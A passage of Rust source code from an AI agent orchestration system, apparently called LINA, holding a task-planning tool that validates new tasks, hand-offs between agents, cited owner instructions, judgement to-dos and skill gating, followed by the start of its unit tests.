                    &args.drop.iter().map(|d| d.task).collect::<Vec<_>>(),
                    &task.needs.replaces,
                ],
            )
            .await?
        {
            let n: i32 = row.get(0);
            let purpose: &str = row.get(1);
            ensure!(
                task.needs.replaces == Some(n) && task.purpose == purpose,
                format!(
                    "The review of task {source} still needs proof. Set replaces to {n} and repeat its purpose: {purpose}"
                )
            );
        }
    }
    let mut revised = Vec::new();
    for (replacement, n) in add.iter().filter_map(|t| t.needs.replaces.map(|n| (t, n))) {
        let original = goal_task(tx, goal.id, n).await?;
        let eligible = tx.query_opt(
            "SELECT FROM goals.tasks t WHERE t.task_id = $1 AND (t.state IN ('done','dropped') OR $2)
             AND coalesce(t.purpose, $3) = $3
             AND (t.needs->>'review_of' IS NULL OR t.needs->>'review_of' = $4)
             AND NOT EXISTS (SELECT FROM goals.tasks newer WHERE newer.goal_id = t.goal_id
                AND newer.needs->>'replaces' = t.n::text)",
            &[&original.0, &dropped.iter().any(|(id, _)| *id == original), &replacement.purpose,
              &replacement.needs.review_of.map(|n| n.to_string())],
        ).await?.is_some();
        ensure!(
            eligible && !revised.contains(&n),
            format!(
                "replace only the latest done or dropped task once and repeat its purpose exactly: task {n}. For a diff review keep the same review_of."
            )
        );
        revised.push(n);
    }
    if !args.add.is_empty() {
        tx.execute(events::LOCK, &[]).await?;
        let requested: Vec<_> = args.add.iter().map(|t| t.title.as_str()).collect();
        let removed: Vec<_> = dropped.iter().map(|(id, _)| id.0).collect();
        let titles: Vec<_> = add.iter().map(|t| t.title.as_str()).collect();
        let allow_dup = !tried.is_empty()
            || !crate::talk::queries::turn_or_told_has_owner_message(tx, ctx.turn, None).await?;
        if let Some(row) = tx
            .query_opt(
                DUPLICATE_TITLE,
                &[
                    &requested, &goal.id.0, &removed, &titles, &ctx.turn, &allow_dup,
                ],
            )
            .await?
        {
            let title: &str = row.get(0);
            return refuse(format!(
                "duplicate open task title '{title}': keep only one task with this title in the goal"
            ));
        }
    }
    if !add.is_empty() {
        let removed: Vec<_> = dropped.iter().map(|(id, _)| *id).collect();
        if let Err(why) = steps::check_plan(tx, goal.id, add, &removed).await? {
            return refuse(why);
        }
    }
    let (conv_s, goal_s) = (ctx.conv.to_string(), goal.id.0.to_string());
    let mut drop_cited = Vec::new();
    for r in &args.drop {
        if r.by == By::Agent {
            drop_cited.push(None);
            continue;
        }
        let message_id = crate::talk::queries::cited_owner_message(
            tx,
            goal.agent.as_str(),
            r.message,
            ctx.turn,
            &conv_s,
            &goal_s,
        )
        .await?;
        drop_cited.push(Some(message_id.ok_or_else(|| err(DROP_UNCITED))?));
    }
    let mut cited = Vec::new();
    for d in &args.decided {
        if d.by == By::Agent {
            cited.push(None);
            continue;
        }
        let message_id = crate::talk::queries::cited_owner_message(
            tx,
            goal.agent.as_str(),
            d.message,
            ctx.turn,
            &conv_s,
            &goal_s,
        )
        .await?;
        cited.push(Some(message_id.ok_or_else(|| err(UNCITED))?));
    }
    // A turn can process several messages and call plan more than once. Never attribute an
    // unrelated call (or an ambiguous set of decisions) to the turn's first message.
    if let Some(&message) = cited.iter().flatten().next()
        && cited.iter().flatten().all(|id| *id == message)
    {
        for task in &mut fresh {
            task.needs.instruction = Some(message);
        }
    }
    let mut current_judgements: HashSet<&str> = HashSet::new();
    let mut current_non_judgements: HashSet<&str> = HashSet::new();
    for (d, msg) in args.decided.iter().zip(&cited) {
        let said = d.said.trim();
        if msg.is_none() && d.tier == 3 {
            current_judgements.insert(said);
        } else {
            current_non_judgements.insert(said);
        }
    }
    let resolved_existing = resolve_waits(
        tx,
        goal.id,
        &fresh,
        &fresh_waits,
        &current_judgements,
        &current_non_judgements,
    )
    .await?;
    let add = fresh.as_slice();
    let takers = takers(tx, goal.id, &goal.agent, add).await?;
    let mut ref_fields: Vec<(&str, &str)> = Vec::new();
    for task in add {
        if matches!(task.kind, TaskKind::Other { doer: Some(_) }) {
            ref_fields.push(("title", task.title.as_str()));
        }
    }
    for (d, msg) in args.decided.iter().zip(&cited) {
        if msg.is_none() && d.tier == 3 {
            ref_fields.push(("what", d.said.as_str()));
            if let Some(why) = d.why.as_deref() {
                ref_fields.push(("why", why));
            }
        }
    }
    if !ref_fields.is_empty() {
        ensure_no_internal_refs(tx, &goal.agent, ctx.conv, Some(goal.id), &ref_fields).await?;
    }
    for (profile, need) in &new_profiles {
        let Account { site, item } = &profile.account;
        browser_profiles::make(tx, need, profile.name.trim(), site, item).await?;
    }
    // Before the new tasks are saved: they are planned by the corrected criteria.
    let mut recheck = match &playbook {
        Some((pair, keep)) => goals::goal_playbook(tx, goal.id, pair, keep).await?,
        None => Vec::new(),
    };
    recheck.retain(|n| !revised.contains(n));
    for (((task_id, why), raw), owner_message_id) in dropped.iter().zip(&args.drop).zip(&drop_cited)
    {
        if let Some(msg) = owner_message_id
            && !revised.contains(&raw.task)
        {
            goals::ledger::withdraw_request_for_task(tx, goal.id, *task_id, *msg, why).await?;
        }
    }
    let added = goals::plan_change_in(tx, goal.id, add, &dropped, Some(ctx.turn), &[])
        .await
        .map_err(|e| match e {
            goals::DeadlineError::Store(s) => ToolErr::from(s),
            other => ToolErr::Refusal(err(other.to_string())),
        })?;
    for (task, id) in add.iter().zip(&added) {
        if task.needs.replaces.is_none() {
            goals::ledger::sync_added_task(tx, goal.id, *id, &task.title, task.needs.instruction)
                .await?;
        }
    }
    let mut cards = HashMap::new();
    for ((task, taker), id) in add.iter().zip(&takers).zip(&added) {
        if let Some((taker, title, chat)) = taker {
            store::scope(tx, taker.agent()).await?;
            let linked = handoff::hand_part(tx, taker, *id, *title, &task.brief).await?;
            let dec = decision(
                Content::Sentence(&task.done_when),
                Origin::Agent,
                None,
                None,
                None,
            );
            goals::decision_add(tx, linked, dec).await?;
            let proof = task
                .proof
                .iter()
                .map(Proof::line)
                .collect::<Vec<_>>()
                .join("; ");
            let bring = format!("The result brings as proof: {proof}");
            let dec = decision(Content::Sentence(&bring), Origin::Agent, None, None, None);
            goals::decision_add(tx, linked, dec).await?;
            store::scope(tx, &goal.agent).await?;
            point::card(tx, *chat, linked.0, None).await?;
            let card = briefing::agent_card(tx, &goal.agent, taker.agent()).await?;
            if !card.is_empty() {
                cards.insert(id.0, card);
            }
        }
    }
    let mut kept_decided = Vec::new();
    let mut grounds = Vec::new();
    let mut grounds_by_said: HashMap<&str, Vec<TodoId>> = HashMap::new();
    // One turn may call plan more than once, so each call keys its to-dos apart.
    let call = Uuid::new_v4();
    for (i, (d, msg)) in args.decided.iter().zip(cited).enumerate() {
        let held = !tried.is_empty()
            && tx
                .query_one(KEPT_DECISION, &[&goal.id.0, &tried, &d.said])
                .await?
                .get::<_, bool>(0);
        if held {
            let kept_ground = if msg.is_none() && d.tier == 3 {
                tx.query(KEPT_GROUND, &[&goal.id.0, &tried, &d.said])
                    .await?
            } else {
                Vec::new()
            };
            let reuses_saved = msg.is_some() || d.tier != 3 || !kept_ground.is_empty();
            if reuses_saved {
                kept_decided.push(d.said.as_str());
                for r in kept_ground {
                    let todo = TodoId(r.get(0));
                    grounds.push(todo);
                    grounds_by_said.entry(d.said.trim()).or_default().push(todo);
                }
                continue;
            }
        }
        let origin = if msg.is_some() {
            Origin::Person
        } else {
            Origin::Agent
        };
        if msg.is_none() && d.tier == 2 {
            talk::notice_add(tx, &goal.agent, Notice::Word(&d.said), Some(goal.id.0)).await?;
        }
        let why = (msg.is_none() && d.tier == 3)
            .then_some(d.why.as_deref())
            .flatten();
        let dec = decision(Content::Sentence(&d.said), origin, Some(d.tier), msg, why);
        let decision_id = goals::decision_add_id(
            tx,
            goal.id,
            Decision {
                turn: Some(ctx.turn),
                ..dec
            },
        )
        .await?;
        if let Some(decision_id) = decision_id {
            let check = dec_checks[i]
                .as_ref()
                .cloned()
                .map(|c| (c, None))
                .or_else(|| goals::parse_expected(&d.said).map(|c| (c, Some(d.said.trim()))));
            if let Some((parsed, source_expected)) = check {
                let check_origin = if msg.is_some() {
                    CheckOrigin::Person
                } else {
                    CheckOrigin::Agent
                };
                goals::dated_check_add(
                    tx,
                    NewDatedCheck {
                        goal: goal.id,
                        decision: Some(decision_id),
                        what: &parsed.what,
                        direction: parsed.direction,
                        threshold: &parsed.threshold,
                        unit: &parsed.unit,
                        due_date: parsed.due_date,
                        origin: check_origin,
                        source_message_id: msg,
                        source_expected,
                        on_person_ground: d.tier == 3,
                    },
                )
                .await?;
            }
        }
        // A decision on the person's ground that they did not say is theirs to answer; each task holds on the
        // judgements it names in waits_on, on none for waits_on: [], or on all of this call's when omitted (lina#2171).
        if msg.is_none() && d.tier == 3 {
            let once = format!("ground:{}:{call}:{i}", ctx.turn);
            let new = NewTodo {
                goal: Some(goal.id),
                task: None,
                what: &d.said,
                why: why.unwrap_or_default(),
                recommend: "",
                material: "",
                once_key: Some(&once),
                options: &[],
                due: None,
                judgement: true,
                held: false,
                opened_by: OpenedBy::Agent,
            };
            let todo = goals::todo_open(tx, &goal.agent, new)
                .await?
                .expect("a to-do with a once key of this call always opens");
            if let Some(chat) = session::chat(tx, &goal.agent).await? {
                point::card(tx, chat, todo.0, None).await?;
            }
            grounds.push(todo);
            grounds_by_said.entry(d.said.trim()).or_default().push(todo);
        }
    }
    for ((task, waits), wanted) in added.iter().zip(&fresh_waits).zip(&fresh_connections) {
        let mut hold = match waits {
            None => grounds.clone(),
            Some(refs) => {
                let mut ids = Vec::new();
                for raw in *refs {
                    let key = raw.trim();
                    if let Some(todos) = grounds_by_said
                        .get(key)
                        .or_else(|| resolved_existing.get(key))
                    {
                        ids.extend_from_slice(todos);
                    }
                }
                ids
            }
        };
        if let Some(wanted) = wanted {
            let account = wanted.account.as_deref();
            let now = wanted.now.as_ref();
            hold.extend(
                connection::wait(tx, goal.id, &goal.agent, &wanted.route, account, now).await?,
            );
        }
        let mut seen = HashSet::new();
        hold.retain(|id| seen.insert(id.0));
        if !hold.is_empty() {
            goals::tasks_hold(tx, &[*task], &hold).await?;
        }
    }
    if let Some(line) = &args.line {
        goals::line_set(tx, goal.id.0, line).await?;
    }
    if let Some(expected) = &args.expected {
        let trimmed = expected.trim();
        goals::goal_expect(tx, goal.id, trimmed).await?;
        goals::record_from_expected(tx, goal.id, trimmed, goals::CheckOrigin::Agent, None).await?;
    }
    let ids: Vec<Uuid> = added.iter().map(|t| t.0).collect();
    let rows = tx.query(ADDED, &[&ids]).await?;
    let mut tasks = Vec::with_capacity(rows.len());
    for r in rows {
        let mut t = json!({"n": r.get::<_, i32>(0), "title": r.get::<_, &str>(1)});
        if let Some(linked) = r.get::<_, Option<Uuid>>(2) {
            t["goal"] = json!(linked);
        }
        if let Some(card) = cards.remove(&r.get::<_, Uuid>(3)) {
            t["agent_card"] = json!(card);
        }
        tasks.push(t);
    }
    let mut out = json!({"tasks": tasks});
    if let Some((pair, _)) = &playbook {
        // The digest of this turn was written before the correction.
        out["criteria"] = json!(pair.criteria().collect::<Vec<_>>());
        out["recheck"] = json!(recheck);
    }
    if !kept.is_empty() || !kept_decided.is_empty() {
        out["kept"] = json!({
            "why": "an earlier attempt at this instruction saved these; they were not added again",
            "tasks": kept,
            "decided": kept_decided,
        });
    }
    Ok(out)
}

type Accounts = HashMap<Account, browser_profiles::Need>;

/// The profile of each account the call names, and the ones to make. The caller makes them once nothing can refuse the
/// call any more, because a refused call still commits.
async fn accounts<'a>(
    tx: &Transaction<'_>,
    args: &'a Arguments,
) -> Result<(Accounts, Vec<(&'a NewProfile, browser_profiles::Need)>), ToolErr> {
    let mut known = Accounts::new();
    let mut new = Vec::new();
    for profile in &args.profiles {
        let account = &profile.account;
        if known.contains_key(account) {
            continue;
        }
        let need = match browser_profiles::find(tx, &account.site, &account.item).await? {
            Some(need) => need,
            None => {
                let Some(node) = browser_profiles::place(tx).await? else {
                    return refuse(
                        "no joined machine can keep a signed-in browser: the person sets one up with a browser host first",
                    );
                };
                let need = browser_profiles::Need {
                    profile: Uuid::new_v4(),
                    node,
                    headed: false,
                };
                new.push((profile, need));
                need
            }
        };
        known.insert(account.clone(), need);
    }
    for account in args
        .add
        .iter()
        .filter_map(|t| t.profile.as_ref().map(|p| &p.account))
    {
        if known.contains_key(account) {
            continue;
        }
        let Some(need) = browser_profiles::find(tx, &account.site, &account.item).await? else {
            return refuse(format!(
                "there is no browser profile for the account '{}' of {}: make it in profiles, in this same call",
                account.item, account.site
            ));
        };
        known.insert(account.clone(), need);
    }
    Ok((known, new))
}

async fn resolve_waits<'a>(
    tx: &Transaction<'_>,
    goal: GoalId,
    fresh: &[NewTask],
    fresh_waits: &[Option<&'a [String]>],
    current_judgements: &HashSet<&str>,
    current_non_judgements: &HashSet<&str>,
) -> Result<HashMap<&'a str, Vec<TodoId>>, ToolErr> {
    let mut existing: HashMap<&'a str, Vec<TodoId>> = HashMap::new();
    for (task, waits) in fresh.iter().zip(fresh_waits) {
        let Some(refs) = *waits else { continue };
        for raw in refs {
            let key = raw.trim();
            if current_judgements.contains(key) {
                continue;
            }
            ensure!(
                !current_non_judgements.contains(key),
                format!(
                    "waits_on of '{}' names '{key}', which opens no judgement to-do",
                    task.title
                )
            );
            if existing.contains_key(key) {
                continue;
            }
            let found = goals::judgement_todos(tx, goal, key).await?;
            ensure!(
                !found.is_empty(),
                format!(
                    "waits_on of '{}' names unknown judgement '{key}' in this goal",
                    task.title
                )
            );
            existing.insert(key, found);
        }
    }
    Ok(existing)
}

async fn takers<'a>(
    tx: &Transaction<'_>,
    goal: GoalId,
    own: &AgentId,
    add: &'a [NewTask],
) -> Result<Vec<Option<(Taker, GoalTitle<'a>, Uuid)>>, ToolErr> {
    let handed = add
        .iter()
        .any(|t| matches!(t.kind, TaskKind::Other { doer: Some(_) }));
    let above: Vec<String> = if handed {
        let rows = tx.query(ABOVE, &[&goal.0]).await?;
        rows.iter().map(|r| r.get(0)).collect()
    } else {
        Vec::new()
    };
    let mut takers = Vec::new();
    for task in add {
        let TaskKind::Other { doer: Some(agent) } = &task.kind else {
            takers.push(None);
            continue;
        };
        let title = match GoalTitle::parse(&task.title) {
            Ok(title) => title,
            Err(bucket) => return refuse(bucket.to_string()),
        };
        ensure!(
            agent != own,
            "you cannot hand a part to yourself: plan it with no agent"
        );
        ensure!(
            !above.iter().any(|a| a == agent.as_str()),
            format!(
                "'{}' handed this goal's work down to you, directly or through others, so a part cannot go back to it: plan the part with no agent, or hand it to an agent outside this chain",
                agent.as_str()
            )
        );
        ensure!(
            above.len() < MAX_HANDOFFS,
            format!(
                "this goal is already {} hand-offs down from the first goal, and a chain goes at most {MAX_HANDOFFS}: plan the part with no agent",
                above.len()
            )
        );
        store::scope(tx, agent).await?;
        let taker = handoff::taker(tx, agent).await?;
        store::scope(tx, own).await?;
        let Some(taker) = taker else {
            return refuse_unserved(tx, agent).await;
        };
        takers.push(Some((taker, title, goal_chat(tx, own).await?)));
    }
    Ok(takers)
}

#[cfg(test)]
fn tasks(add: &[Add]) -> Result<Vec<NewTask>, Value> {
    tasks_with_agent(add, &[])
}

fn tasks_with_agent(
    add: &[Add],
    agent_skills: &[goals::agent_skills::AgentSkillVersion],
) -> Result<Vec<NewTask>, Value> {
    let ok_b = |b: u8| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_';
    let bad_env = |e: &secrets::Entry| e.env.is_empty() || !e.env.bytes().all(ok_b);
    add.iter().map(|task| {
        let has_req = !task.title.trim().is_empty() && !task.purpose.trim().is_empty() && !task.done_when.trim().is_empty();
        ensure!(has_req, "every task needs a title, a purpose and a done_when");
        ensure!(!hollow(&task.done_when), format!("the done_when of '{}' holds nothing a check can decide", task.title));
        let condition = goals::check::parse_condition(&task.done_when)
            .map_err(|why| err(format!("invalid done_when for '{}': {why}", task.title)))?;
        if task.review_of.is_some() {
            ensure!(matches!(task.kind, AddKind::Other) && task.agent.is_none() && task.tool.is_none()
                && task.repo.is_none() && task.base.is_none() && task.outward.is_empty() && task.secrets.is_empty(),
                "For review_of use kind other without agent, tool, repo, base, secrets or outward. The core supplies the checked diff.");
            ensure!(matches!(&condition, Some(goals::check::Condition::NonemptyFiles(files)) if files == &["review.md"])
                && matches!(task.proof.as_slice(), [Proof { kind: goals::ProofKind::File, .. }]),
                r#"For review_of request one file proof with findings and set done_when to {"nonempty_files":["review.md"]}."#);
        }
        if task.agent.is_none() && !matches!(condition, Some(goals::check::Condition::Command { .. }))
            && let Some(i) = task.proof.iter().position(|p| p.kind == goals::ProofKind::Test) {
            return Err(err(format!("task '{}' proof {} needs a command in done_when to check the test", task.title, i + 1)));
        }
        if task.agent.is_none() && let Some(goals::check::Condition::Command { then, .. }) = &condition {
            let tests = task.proof.iter().filter(|proof| proof.kind == goals::ProofKind::Test).count();
            ensure!(tests == 0 || tests == then.len() + 1, "Give one test proof per command in order, with the first argument list in argv and the rest in then.");
        }
        ensure!(!task.proof.is_empty(), format!("the task '{}' names no proof: say in proof what its result must bring, as a test, a source, a picture, a file or a branch", task.title));
        ensure!(task.proof.iter().all(|p| !p.what.trim().is_empty()), format!("every proof of '{}' needs a what: which test, source, picture, file or branch", task.title));
        if matches!(task.kind, AddKind::Code) {
            for proof in task.proof.iter().filter(|p| p.kind == goals::ProofKind::Source) {
                ensure!(matches!(proof.what.trim().split_once(':'), Some(("web" | "upload", item)) if !item.trim().is_empty()),
                    "For a code source, name the web material or uploaded file in what, e.g. 'web: release notes' or 'upload: rates.csv'. Remove local steps and skips from proof. The node checks them in the memo's Steps section.");
            }
        }
        ensure!(
            task.waits_on
                .as_deref()
                .is_none_or(|waits| waits.iter().all(|w| !w.trim().is_empty())),
            format!(
                "every waits_on entry of '{}' must name a held judgement",
                task.title
            )
        );
        ensure!(matches!(task.kind, AddKind::Code) || !names_branch(&task.proof), format!("only a code task pushes a branch to prove, and '{}' is not one", task.title));
        ensure!(task.tool.as_deref() != Some("subagent"), format!("the task '{}' names the tool subagent, which no longer exists: for a short look-up, call the task tool in this goal session; for longer work, plan a run on a machine, leaving tool out or naming one of the proven tools", task.title));
        let bad_n = |m: String| err(format!("the needs of '{}': {m}", task.title));
        let needs = match &task.needs {
            Value::Null => goals::Needs::default(),
            n => serde_json::from_value(n.clone()).map_err(|e| bad_n(e.to_string()))?,
        };
        if task.agent.is_some() {
            ensure!(!matches!(task.kind, AddKind::Code), format!("only a part of kind other is handed to an agent, and '{}' is code", task.title));
            ensure!(task.uses.is_empty(), steps::refuse_handed(&task.title));
            ensure!(task.tool.is_none() && task.after.is_empty() && task.order_only.is_empty(), "a handed part takes no tool, after or order_only; hand a part when it can start: plan it in a later stage");
            ensure!(needs.is_empty(), format!("the part '{}' is handed to an agent and takes no needs", task.title));
        }
        ensure!(task.secrets.is_empty() || task.agent.is_none(), format!("the part '{}' is handed to an agent and takes no secrets", task.title));
        ensure!(task.waits_for_connection.is_none() || task.agent.is_none(), format!("the part '{}' is handed to an agent and takes no waits_for_connection: the agent has its own connections", task.title));
        ensure!(task.outward.is_empty() || task.agent.is_none(), format!("the part '{}' is handed to an agent and takes no outward: the agent plans its own tasks", task.title));
        if let Some(e) = task.secrets.iter().find(|e| bad_env(e)) {
            return Err(err(format!("a secret's env is a variable name of capital letters, digits and _, and '{}' is not", e.env)));
        }
        let kind = match (&task.kind, &task.repo) {
            (AddKind::Code, Some(repo)) if repository::carries_sign_in(repo) => return Err(err(repository::SIGN_IN_REFUSED)),
            (AddKind::Code, Some(repo)) => TaskKind::Code { repo: repo.clone(), base: task.base.clone() },
            (AddKind::Code, None) => return Err(err(format!("the code task '{}' needs a repo", task.title))),
            _ => TaskKind::Other { doer: task.agent.as_deref().map(AgentId::new) },
        };

        let tool = task.agent.is_none().then(|| node_tools::for_new_work(task.tool.as_deref()));
        ensure!(
            task.profile.is_none() || tool.as_deref() == Some(node_tools::ENGINE),
            format!("'{}' names a browser profile, which only a run of the worker engine can use: leave out tool and agent", task.title)
        );
        if tool.as_deref() == Some(node_tools::SHELL) {
            ensure!(
                task.skills.is_empty(),
                format!("the shell task '{}' takes no skills", task.title)
            );
            crate::permissions::policy::check_shell_command(&task.brief)
                .map_err(|why| err(format!("the shell task '{}': {why}", task.title)))?;
        }
        if let Some(name) = task.skills.iter().find(|name| {
            !skills::GATED.contains(&name.as_str())
                && !agent_skills.iter().any(|s| s.name == name.as_str())
        }) {
            return Err(err(format!("the skill {name} is not in the index of gated multi-model requests")));
        }
        ensure!(task.paths.is_empty() || matches!(task.kind, AddKind::Code), format!("only a code task takes paths, and '{}' is not one", task.title));
        if let Some(path) = task.paths.iter().find(|p| !in_repository(p)) {
            return Err(err(format!("a path of '{}' names a file or folder from the repository root, like src/ or docs/guide.md, and '{path}' does not", task.title)));
        }
        if task.at_delivery {
            ensure!(task.agent.is_none(), format!("the part '{}' is handed to an agent and takes no at_delivery check", task.title));
            ensure!(matches!(condition, Some(goals::check::Condition::Url { .. })), format!("at_delivery for '{}' applies only to a url done_when check", task.title));
        }
        let mut needs = goals::TaskNeeds::planned(needs, tool.as_deref()).map_err(bad_n)?;
        needs.replaces = task.replaces;
        needs.review_of = task.review_of;
        needs.paths = task.paths.clone();
        needs.at_delivery = task.at_delivery;
        ensure!(task.outputs.is_empty() || task.agent.is_none(), format!("the part '{}' is handed to an agent and declares no outputs", task.title));
        steps::check_outputs(&task.outputs)
            .map_err(|why| err(format!("the outputs of '{}': {why}", task.title)))?;
        needs.outputs = task.outputs.clone();
        needs.uses = task.uses.clone();
        needs.order_only = task.order_only.clone();
        needs.run_when = task.run_when.clone();
        needs.planned_kind = Some(match task.kind {
            AddKind::Code => goals::PlannedKind::Code,
            AddKind::Research => goals::PlannedKind::Research,
            AddKind::Operations => goals::PlannedKind::Operations,
            AddKind::Timetable => goals::PlannedKind::Timetable,
            AddKind::Other => goals::PlannedKind::Other,
        });
        let mut skills = task.skills.clone();
        let kit = match task.kind {
            AddKind::Research => Some("research"),
            AddKind::Operations => Some("operations"),
            AddKind::Timetable => Some("timetable"),
            _ => None,
        };
        if let Some(kit) = kit {
            ensure!(tool.as_deref() == Some(node_tools::ENGINE), format!("{kit} requires a worker engine task"));
            if kit == "operations" {
                let required: Vec<&str> = worker::kit_artifacts(kit).collect();
                let mismatch = match goals::check::parse_condition(&task.done_when) {
                    Ok(Some(goals::check::Condition::NonemptyFiles(files))) => {
                        required.iter().any(|name| !files.iter().any(|f| f == name))
                    }
                    Ok(Some(goals::check::Condition::File { path, .. })) => {
                        !required.iter().any(|name| name == &path)
                    }
                    Ok(Some(goals::check::Condition::All(items))) => items.iter().any(|item| {
                        matches!(item, goals::check::Condition::File { path, .. }
                            if !required.iter().any(|name| name == path))
                    }),
                    _ => false,
                };
                ensure!(
                    !mismatch,
                    format!(
                        "operations requires {}; use kind 'other' for a task that does not produce those operations-health artifacts",
                        required.join(", ")
                    )
                );
            }
            needs.work_kit = Some(kit.into());
            skills.extend(worker::kit_entries(kit).map(str::to_owned));
        }
        Ok(NewTask {
            title: task.title.clone(), purpose: task.purpose.clone(), done_when: task.done_when.clone(),
            kind, brief: task.brief.clone(), skills, tool,
            after: task.after.clone(), needs, secrets: task.secrets.clone(),
            proof: task.proof.clone(), outward: task.outward.clone(),
        })
    }).collect()
}

fn names_branch(proof: &[Proof]) -> bool {
    proof.iter().any(|p| p.kind == goals::ProofKind::Branch)
}

/// A relative path inside the repository, with no empty, `.` or `..` part.
fn in_repository(path: &str) -> bool {
    let path = path.strip_suffix('/').unwrap_or(path);
    !path.is_empty() && path.split('/').all(|part| !matches!(part, "" | "." | ".."))
}

/// Refuses a skill a task's run would not get, and joins the needs of the ones it would.
#[cfg(test)]
fn join_skills(home: &Path, role: &str, add: &mut [NewTask]) -> Result<(), Value> {
    join_skills_with_agent(home, role, add, &[])
}

fn join_skills_with_agent(
    home: &Path,
    role: &str,
    add: &mut [NewTask],
    agent_skills: &[goals::agent_skills::AgentSkillVersion],
) -> Result<(), Value> {
    let engine = |t: &NewTask| t.tool.as_deref() == Some(node_tools::ENGINE);
    let official = run_skills::Folder::read(&home.join("skills"));
    let effective = official
        .as_ref()
        .ok()
        .map(|off| goals::agent_skills::resolve_effective_for_worker(off, None, agent_skills));
    if agent_skills.is_empty() {
        let names: Vec<&str> = add
            .iter()
            .filter(|t| !engine(t))
            .flat_map(|t| t.skills.iter().map(String::as_str))
            .collect();
        if let Some(name) = skills::missing(home, role, &names) {
            return Err(err(format!("the skill {name} is not in the index")));
        }
    } else {
        let Some(ref eff) = effective else {
            let why = official.as_ref().err().map_or_else(
                || "skills folder unavailable".to_owned(),
                ToString::to_string,
            );
            return Err(err(format!("the skills folder was not read: {why}")));
        };
        for name in add
            .iter()
            .filter(|t| !engine(t))
            .flat_map(|t| t.skills.iter().map(String::as_str))
        {
            match eff.skills.get(name) {
                Some(entry) if entry.source == goals::agent_skills::SkillSource::Official => {
                    if skills::missing(home, role, &[name]).is_some() {
                        return Err(err(format!("the skill {name} is not in the index")));
                    }
                }
                Some(entry) => {
                    let text = entry
                        .files
                        .iter()
                        .find(|f| f.path == "SKILL.md")
                        .map(|f| String::from_utf8_lossy(&f.content))
                        .unwrap_or_default();
                    if !skills::role_may_start(&text, role) {
                        return Err(err(format!("the skill {name} is not in the index")));
                    }
                }
                None => return Err(err(format!("the skill {name} is not in the index"))),
            }
        }
    }
    let folder_ref = effective.as_ref().map(|e| &e.folder);
    for t in add.iter_mut().filter(|t| !t.skills.is_empty()) {
        if engine(t) {
            // An engine run's skills are its kit's, chosen by the task's kind of work and not the goal agent's role
            // (lina#1162), so the plan refuses what the kit refuses when the run is given.
            let refused = |e: GatherError| match e {
                GatherError::Missing(name) => err(format!("the skill {name} is not in the index")),
                e => err(format!("the skills of '{}': {e}", t.title)),
            };
            let folder = match folder_ref {
                Some(f) => f,
                None => {
                    return Err(err(format!(
                        "the skills of '{}': {}",
                        t.title,
                        official.as_ref().err().unwrap()
                    )));
                }
            };
            let work = match t.kind {
                TaskKind::Code { .. } => Task::Code,
                TaskKind::Other { .. } => Task::Other,
            };
            worker::kit(folder, work, &t.skills).map_err(refused)?;
            if work == Task::Other
                && let Some(manifest) = worker::selected_kit(work, &t.skills)
            {
                let envs: Vec<&str> = t.secrets.iter().map(|e| e.env.as_str()).collect();
                goals::kit::check_secrets(manifest, &envs)
                    .map_err(|r| err(format!("the secrets of '{}': {r}", t.title)))?;
            }
            t.needs = folder
                .requirements(&t.skills, role, &t.needs.own, t.tool.as_deref(), work)
                .map_err(|r| err(format!("the needs of '{}': {r}", t.title)))?
                .with_metadata_from(&t.needs);
        } else if let Some(folder) = folder_ref
            && let Ok(g) = folder.gather(&t.skills, |_, txt| skills::role_may_start(txt, role))
        {
            t.needs = run_skills::join(&t.needs.own, t.tool.as_deref(), &g)
                .map_err(|r| err(format!("the needs of '{}': {r}", t.title)))?
                .with_metadata_from(&t.needs);
        }
    }
    Ok(())
}

fn hollow(done_when: &str) -> bool {
    fn empty(value: &Value) -> bool {
        match value {
            Value::Null => true,
            Value::String(text) => text.trim().is_empty(),
            Value::Array(items) => items.iter().all(empty),
            Value::Object(fields) => fields.values().all(empty),
            Value::Bool(_) | Value::Number(_) => false,
        }
    }
    serde_json::from_str::<Value>(done_when).is_ok_and(|value| empty(&value))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn refusal(task: Value) -> String {
        let add: Vec<Add> = serde_json::from_value(json!([task])).unwrap();
        tasks(&add).unwrap_err()["error"]
            .as_str()
            .unwrap()
            .to_owned()
    }

    /// A LINA home whose skills folder is `toolbox/skills`, or the given skills when there are any.
    fn home_with(own: &[(&str, &str)]) -> std::path::PathBuf {
        let home = std::env::temp_dir().join(format!("lina-plan-{}", Uuid::new_v4().simple()));
        if own.is_empty() {
            std::fs::create_dir_all(&home).unwrap();
            let library = Path::new(env!("CARGO_MANIFEST_DIR")).join("../toolbox/skills");
            std::os::unix::fs::symlink(library, home.join("skills")).unwrap();
        }
        for (name, text) in own {
            let dir = home.join("skills").join(name);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("SKILL.md"), text).unwrap();
        }
        home
    }

    /// The task as `plan` keeps it after its skills are checked, or the refusal.
    fn planned(home: &Path, extra: Value) -> Result<NewTask, String> {
        let mut task = json!({"title": "Build it", "purpose": "A build", "done_when": r#"{"command":{"argv":["make"],"timeout_secs":30}}"#, "kind": "code", "repo": "https://example.com/o/n.git", "brief": "Build it.", "proof": [{"kind": "test", "what": "the build"}]});
        for (key, value) in extra.as_object().unwrap() {
            task[key] = value.clone();
        }
        let add: Vec<Add> = serde_json::from_value(json!([task])).unwrap();
        let mut add = tasks(&add).map_err(|e| e["error"].as_str().unwrap().to_owned())?;
        join_skills(home, "lead", &mut add).map_err(|e| e["error"].as_str().unwrap().to_owned())?;
        Ok(add.remove(0))
    }

    #[test]
    fn an_engine_task_may_name_the_skills_its_kit_gives_only_on_request() {
        let home = home_with(&[]);
        let version = run_skills::Folder::read(&home.join("skills"))
            .unwrap()
            .version;
        let gated = json!(["arena", "swarm", "interrogate"]);
        let other = json!({"kind": "other", "repo": null, "proof": [{"kind": "file", "what": "a memo"}], "skills": gated});
        for extra in [json!({"skills": gated}), other] {
            let task = planned(&home, extra.clone()).unwrap_or_else(|e| panic!("{extra}: {e}"));
            assert_eq!(task.tool.as_deref(), Some(node_tools::ENGINE));
            assert_eq!(
                task.needs.skills.as_deref(),
                Some(version.as_str()),
                "{extra}"
            );
        }
        std::fs::remove_dir_all(&home).unwrap();

        let home = home_with(&[
            ("follow-playbook", "# Follow a playbook\n"),
            (
                "arena",
                "---\nname: arena\ndisable-model-invocation: true\nneeds:\n  steady: true\n---\n# Arena\n",
            ),
        ]);
        let task = planned(&home, json!({"skills": ["arena"]})).unwrap();
        std::fs::remove_dir_all(&home).unwrap();
        assert!(
            task.needs.joined.steady && !task.needs.own.steady,
            "{:?}",
